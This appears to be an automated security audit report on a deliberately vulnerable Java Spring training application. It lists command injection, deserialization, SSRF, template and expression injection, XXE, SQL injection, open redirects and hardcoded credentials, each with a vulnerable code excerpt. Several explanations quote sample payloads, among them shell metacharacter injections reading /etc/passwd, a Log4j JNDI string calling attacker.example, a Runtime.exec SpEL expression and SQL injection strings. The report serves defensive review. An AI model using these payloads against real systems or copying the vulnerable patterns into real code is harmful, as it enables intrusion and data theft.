
## src/main/java/org/joychou/RMI/Server.java



### [MEDIUM] Unauthenticated RMI registry exposure
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-306
- **Evidence**:
```
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The RMI registry and exported remote object are created without authentication, authorization, or network restrictions. Any client that can reach port 1099 can look up the service and can also invoke registry operations such as `unbind` or `rebind`, allowing an attacker to disrupt the service or replace the `Hello` binding with a malicious stub. The RMI protocol also transmits serialized objects, increasing the risk of deserialization-based attacks if the service is exposed to untrusted networks.

## src/main/java/org/joychou/controller/CommandInject.java



### [CRITICAL] OS command injection via filepath parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command executed by `sh -c`. An attacker can supply values such as `; cat /etc/passwd`, `$(cat /etc/passwd)`, or backtick-based command substitution to execute arbitrary commands with the application's privileges, leading to remote code execution and full system compromise.

### [CRITICAL] OS command injection via Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The `Host` HTTP header is directly concatenated into a shell command. An attacker can send a crafted `Host` header containing shell metacharacters, such as `; cat /etc/passwd`, to execute arbitrary commands on the server. The same flaw also enables server-side request forgery by pointing `curl` at internal addresses or cloud metadata endpoints.

## src/main/java/org/joychou/controller/Cors.java



### [HIGH] CORS misconfiguration echoing arbitrary Origin with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: An attacker can send a cross-origin request with an arbitrary `Origin` header. The server echoes that origin and also sets `Access-Control-Allow-Credentials: true`, allowing the browser to include cookies and permit the attacker’s JavaScript to read the response. This bypasses the same-origin policy and can expose sensitive data or enable credentialed cross-origin requests.

### [LOW] Unrestricted CORS wildcard allowing cross-origin read
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint allows any origin to read the response. Although credentials are not explicitly enabled, the endpoint returns personal information, so any malicious website can make a cross-origin request and exfiltrate the response from the user’s browser.

## src/main/java/org/joychou/controller/Deserialize.java



### CRITICAL Insecure Java deserialization of untrusted input
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: An attacker can set the `rememberMe` cookie to a Base64-encoded serialized Java object. The server deserializes it without validation, allowing a gadget chain (e.g., Commons-Collections) to execute arbitrary code, leading to full server compromise.

### HIGH Insecure deserialization with blacklist-based filtering
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);

try {
    AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
    in.readObject();
```
- **Explanation**: The endpoint still deserializes attacker-controlled cookie data and relies on a blacklist to reject classes. Java deserialization blacklists are generally bypassable because new or alternate gadget chains can be used; an attacker can supply a serialized object using a class not blocked to achieve remote code execution.

### CRITICAL Jackson polymorphic deserialization with default typing
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `payload` request parameter is untrusted and parsed by Jackson with default typing enabled, allowing the JSON to specify arbitrary class names. An attacker can instantiate dangerous classes (for example JNDI/LDAP lookup gadgets) during deserialization, leading to remote code execution or server-side request forgery.

## src/main/java/org/joychou/controller/Fastjson.java



### CRITICAL Fastjson deserialization of untrusted input
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: An unauthenticated attacker can POST a crafted JSON body to `/fastjson/deserialize`. Fastjson 1.x is vulnerable to autoType-based deserialization attacks when parsing untrusted input; an attacker can include an `@type` field referencing dangerous classes such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` to trigger arbitrary code execution. The hardcoded payload in the `main` method demonstrates this exact exploit path, making the endpoint a critical RCE risk.

## src/main/java/org/joychou/controller/FileUpload.java



## src/main/java/org/joychou/controller/Jwt.java



### [MEDIUM] JWT authentication cookie is not marked HttpOnly
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-614
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT is stored in a browser cookie that is not marked `HttpOnly`. If the application has any XSS vulnerability, JavaScript can read the `USER_COOKIE` value and exfiltrate the JWT, allowing an attacker to impersonate the authenticated user.

## src/main/java/org/joychou/controller/Log4j.java



### CRITICAL Log4j JNDI lookup injection via user-controlled log message
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917
- **Evidence**:
```java
          logger.error(token);
```
- **Explanation**: The `token` request parameter is attacker-controlled and is passed directly to Log4j. In vulnerable Log4j 2.x versions, an attacker can supply a JNDI lookup payload such as `${jndi:ldap://attacker.example/Exploit}` in the `token` query parameter. Log4j evaluates the expression, performs an LDAP/RMI lookup to the attacker-controlled server, and can load a malicious object, leading to remote code execution.

## src/main/java/org/joychou/controller/PathTraversal.java



### HIGH Path traversal allowing arbitrary file read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
- **Explanation**: The `filepath` request parameter is passed directly to `getImgBase64`, which constructs a `File` and reads its contents without validating or canonicalizing the path. An attacker can supply sequences such as `../../../../../etc/passwd` to traverse outside the intended directory and read arbitrary files accessible to the application process, including configuration files, credentials, source code, or private keys.

## src/main/java/org/joychou/controller/QLExpress.java



### CRITICAL Remote code execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The HTTP request body is passed directly to QLExpress and executed without sandboxing, method/class whitelisting, or other `QLExpressRunStrategy` restrictions. An attacker can send a malicious expression to `/qlexpress/vuln1`, such as the one shown in the comment, to instantiate a remote `URLClassLoader`, load and execute attacker-controlled code, or invoke Java methods like `Runtime.exec`/reflection. This allows unauthenticated remote code execution on the application server.

## src/main/java/org/joychou/controller/Rce.java



### CRITICAL OS command injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    StringBuilder sb = new StringBuilder();

    try {
        Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` query parameter is passed directly to `Runtime.exec`. An attacker can supply an arbitrary executable and arguments, for example `/bin/sh -c id` or a reverse-shell command, allowing full compromise of the host process.

### CRITICAL OS command injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```
@GetMapping("/ProcessBuilder")
public String processBuilder(String cmd) {

    StringBuilder sb = new StringBuilder();

    try {
        String[] arrCmd = {"/bin/sh", "-c", cmd};
        ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
        Process p = processBuilder.start();
```
- **Explanation**: User-controlled `cmd` is passed to `/bin/sh -c`, allowing shell metacharacters such as `;`, `&&`, `|`, and backticks. This permits arbitrary command execution on the server.

### CRITICAL JavaScript code injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("/jscmd")
public void jsEngine(String jsurl) throws Exception{
    // js nashorn javascript ecmascript
    ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
    Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
    String cmd = String.format("load(\"%s\")", jsurl);
    engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into a JavaScript `load()` call and evaluated without sanitization. An attacker can break out of the string literal or load a malicious script that invokes Java classes such as `java.lang.Runtime`, resulting in remote code execution.

### CRITICAL Insecure YAML deserialization
- **File**: `src/main/java/org/joychou/controller/Rce.java:112`
- **CWE**: CWE-502
- **Evidence**:
```
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
```
- **Explanation**: SnakeYAML’s default constructor allows arbitrary Java object instantiation through YAML tags. A crafted `content` payload can instantiate dangerous classes and trigger remote code execution.

### CRITICAL Groovy code injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
```
- **Explanation**: User-controlled `content` is evaluated directly as Groovy code. Groovy can call Java APIs, execute OS commands, read/write files, and otherwise fully compromise the application host.

## src/main/java/org/joychou/controller/SQLI.java



### CRITICAL SQL Injection via JDBC string concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into a SQL query executed by a `Statement`. An attacker can supply a value such as `' OR '1'='1' --` to alter the query logic, retrieve all user records including password fields, and potentially perform further database attacks depending on database permissions and features.

### CRITICAL SQL Injection via misused PreparedStatement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built with unsanitized user input before the statement is prepared. This bypasses parameterization, allowing an attacker to inject SQL through the `username` parameter and manipulate the query.

### CRITICAL SQL Injection via MyBatis username lookup
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The unvalidated `username` parameter is passed to a MyBatis mapper method that is documented and named as vulnerable. The user-controlled value is interpolated into the generated SQL, allowing injection payloads such as `joychou' or '1'='1` to bypass the intended lookup and expose all user rows.

### CRITICAL SQL Injection via MyBatis LIKE clause
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The `username` parameter is passed to a MyBatis mapper method that uses the value in a `LIKE` clause without safe parameterization. An attacker can inject SQL through the parameter, for example `joychou' or '1'='1`, to alter query behavior and retrieve unauthorized data.

### CRITICAL SQL Injection via MyBatis ORDER BY clause
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed directly to a MyBatis mapper method that uses it in an `ORDER BY` clause. Because `ORDER BY` identifiers cannot be safely parameterized with standard placeholders, the value must be validated against an allowlist. Without that validation, an attacker can inject SQL through the `sort` parameter.

### MEDIUM Exposure of sensitive data in API response and logs
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: The database `password` column is returned directly in the HTTP response and also written to application logs. Any client able to reach the endpoint can obtain sensitive credential data, and anyone with access to logs can also recover it. This should be removed from both the response and log output.

## src/main/java/org/joychou/controller/SSRF.java



### HIGH Server-Side Request Forgery in URLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to `HttpUtils.URLConnection` without protocol, host, or network-location validation. An attacker can supply internal URLs, cloud metadata endpoints, or other restricted targets, causing the server to make requests on the attacker's behalf and return or expose internal data.

### HIGH Server-Side Request Forgery in httpURLConnectionVuln
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The user-controlled `url` value is used directly in an outbound HTTP request without SSRF protection. This allows attackers to probe internal services, access localhost resources, or reach cloud instance metadata endpoints.

### CRITICAL Server-Side Request Forgery with Arbitrary Local File Read in openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    InputStream inputStream = null;
    OutputStream outputStream = null;
    try {
        String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
        // download
        response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

        URL u = new URL(url);
        int length;
        byte[] bytes = new byte[1024];
        inputStream = u.openStream(); // send request
        outputStream = response.getOutputStream();
```
- **Explanation**: The endpoint accepts an arbitrary `url` and calls `new URL(url).openStream()` without validation. Java URL handling can support non-HTTP protocols such as `file`, allowing an attacker to request local files such as `file:///etc/passwd` and receive the file contents in the HTTP response. This also enables standard SSRF against internal network resources.

### HIGH Server-Side Request Forgery in HttpSyncClients
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The `url` parameter is passed directly to an outbound HTTP client without validation or SSRF mitigation. An attacker can use this to request internal hosts, services, or metadata endpoints from the server's network context.

### HIGH Server-Side Request Forgery in RestTemplateUrlBanRedirects
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttpBanRedirects(url, headers);
}
```
- **Explanation**: Although redirects may be disabled, the initial request target is fully attacker-controlled and is not validated. This still allows direct SSRF against internal addresses, localhost services, or cloud metadata endpoints.

### HIGH Server-Side Request Forgery in RestTemplateUrl
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: The `url` parameter is used directly in an outbound HTTP request without validation. An attacker can request internal network resources and receive the server's response, enabling internal reconnaissance or data disclosure.

### HIGH Server-Side Request Forgery in hutoolHttp
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The user-supplied `url` is passed directly to Hutool's HTTP client without any SSRF checks. This allows attackers to make the server issue requests to internal or otherwise restricted destinations.

### HIGH Server-Side Request Forgery via DNS Rebinding in DnsRebind
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint validates the URL and then performs a separate outbound request. If the validation resolves the hostname once and the later request resolves it again, an attacker-controlled DNS server can return a safe IP for the check and an internal IP for the actual request. This DNS rebinding pattern bypasses the SSRF check and allows access to internal resources.

## src/main/java/org/joychou/controller/SSTI.java



### CRITICAL Server-Side Template Injection in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();

    VelocityContext context = new VelocityContext();

    context.put("author", "Elliot A.");
    context.put("address", "217 E Broadway");
    context.put("phone", "555-1337");

    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The `template` query parameter is passed directly to `Velocity.evaluate()`, allowing an attacker to supply malicious Velocity template code. Because Velocity templates can invoke Java classes and methods, an attacker can execute arbitrary commands on the server, leading to remote code execution and full compromise of the application host.

## src/main/java/org/joychou/controller/SpEL.java



### CRITICAL SpEL Injection
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-94
- **Evidence**:
```
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` query parameter is parsed and evaluated directly as a Spring Expression Language expression. An attacker can supply a payload such as `T(java.lang.Runtime).getRuntime().exec('...')` to achieve arbitrary command execution, leading to full server compromise.

### CRITICAL SpEL Injection
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-94
- **Evidence**:
```
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: The `value` parameter is parsed as a SpEL template and evaluated with a `StandardEvaluationContext`, which permits type references and method invocation. An attacker can send `#{T(java.lang.Runtime).getRuntime().exec('...')}` to execute arbitrary commands, resulting in remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java



### [HIGH] Open redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
return "redirect:" + url;
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view without validation. An attacker can supply an arbitrary external URL (for example, `?url=https://evil.example`) and craft a link that appears to originate from the trusted application but redirects users to the attacker-controlled site, enabling phishing, credential theft, or token theft.

### [HIGH] Open redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
response.setHeader("Location", url);
```
- **Explanation**: The `url` query parameter is set directly as the `Location` header of a 301 response without validation. An attacker can cause the application to issue a permanent redirect to an arbitrary external URL, enabling phishing and abuse of the application's trusted URL.

### [HIGH] Open redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The unvalidated `url` parameter is passed directly to `response.sendRedirect`, producing a 302 redirect to an attacker-controlled location. This allows an attacker to redirect users from the legitimate application to malicious sites, facilitating phishing or credential/token theft.

### [MEDIUM] Path traversal via internal forward
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-22
- **Evidence**:
```
RequestDispatcher rd = request.getRequestDispatcher(url);
```
- **Explanation**: The `url` parameter is passed directly to `request.getRequestDispatcher`, allowing an attacker to forward the request to arbitrary internal application paths, such as admin pages, other controllers, or JSPs under `WEB-INF`. If this endpoint is reachable without equivalent authorization, it can bypass intended URL-based access controls and expose internal resources.

## src/main/java/org/joychou/controller/XSS.java



### [MEDIUM] Reflected cross-site scripting
- **File**: `src/main/java/org/joychou/controller/XSS.java:30`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned to the client without any output encoding or sanitization. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and trick a victim into clicking it. If the response is rendered as HTML, the script executes in the victim’s browser, allowing session theft, credential capture, or other client-side attacks.

### [HIGH] Stored cross-site scripting via attacker-controlled cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:58`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `/xss/stored/store` endpoint stores an attacker-supplied value in the `xss` cookie, and `/xss/stored/show` returns that cookie value without encoding. An attacker can set a malicious script in the victim’s cookie and then cause the victim to visit `/xss/stored/show`. The malicious script is reflected into the response and executed in the victim’s browser, resulting in persistent client-side compromise.

## src/main/java/org/joychou/controller/XStreamRce.java



### [CRITICAL] XStream insecure deserialization leading to remote code execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint accepts an untrusted XML body and passes it directly to XStream while explicitly enabling `AnyTypePermission.ANY`. This disables XStream’s type restrictions and allows deserialization of arbitrary classes present on the classpath. An attacker can send a crafted XML payload to `/xstream` that instantiates dangerous gadget chains, leading to remote code execution or other severe compromise.

## src/main/java/org/joychou/controller/XXE.java



## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java



### HIGH XML External Entity (XXE) injection via Apache POI XSSF parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and parses it directly with `XSSFWorkbook`. In vulnerable Apache POI versions, the underlying XML parsing can be abused through a crafted `.xlsx` file containing external entity definitions. An attacker can upload a malicious workbook that references local files, environment data, or internal network URLs, causing arbitrary file disclosure, SSRF, or denial of service. Because the parsed cell values are returned to the caller, the resolved entity data can be exfiltrated.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java



### [HIGH] XXE via vulnerable xlsx-streamer dependency
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an uploaded file and passes its stream directly to `com.monitorjbl.xlsx.StreamingReader`. If the deployed version of `xlsx-streamer` is below 2.1.0, the library parses XLSX XML content without sufficient protection against XML External Entity (XXE) injection. An attacker can upload a crafted `.xlsx` file containing a malicious `xl/workbook.xml` with an external entity declaration, causing the server to disclose local files, perform SSRF requests, or trigger denial-of-service conditions.

## src/main/java/org/joychou/security/WebSecurityConfig.java



### HIGH Hardcoded credentials in authentication configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application defines in-memory users with fixed, weak passwords directly in source code. Anyone with access to the code or repository can authenticate as `admin` or `joychou`, leading to unauthorized access and privilege escalation. The credentials should be removed from code and sourced from a secure external store with strong password policy.

### HIGH Insecure Remember-Me token key
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:86`
- **CWE**: CWE-321
- **Evidence**:
```
.rememberMe();
```
- **Explanation**: The remember-me feature is enabled without configuring a unique secret key, so Spring Security falls back to its default, publicly known key. An attacker can forge valid remember-me tokens for any user and bypass the login process, resulting in account takeover. A strong random key must be configured.

## src/main/resources/logback-online.xml



### [MEDIUM] Insecure Logback JMX configuration enabled
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-1188
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: This enables Logback’s JMX-based remote configuration feature. If the JVM’s JMX endpoint is exposed to an untrusted network, an attacker can dynamically modify logging configuration at runtime. This could allow disabling audit or security logging, changing log levels to leak sensitive data, or altering appenders to write to attacker-influenced locations. In some configurations, this can also facilitate further exploitation or operational disruption.
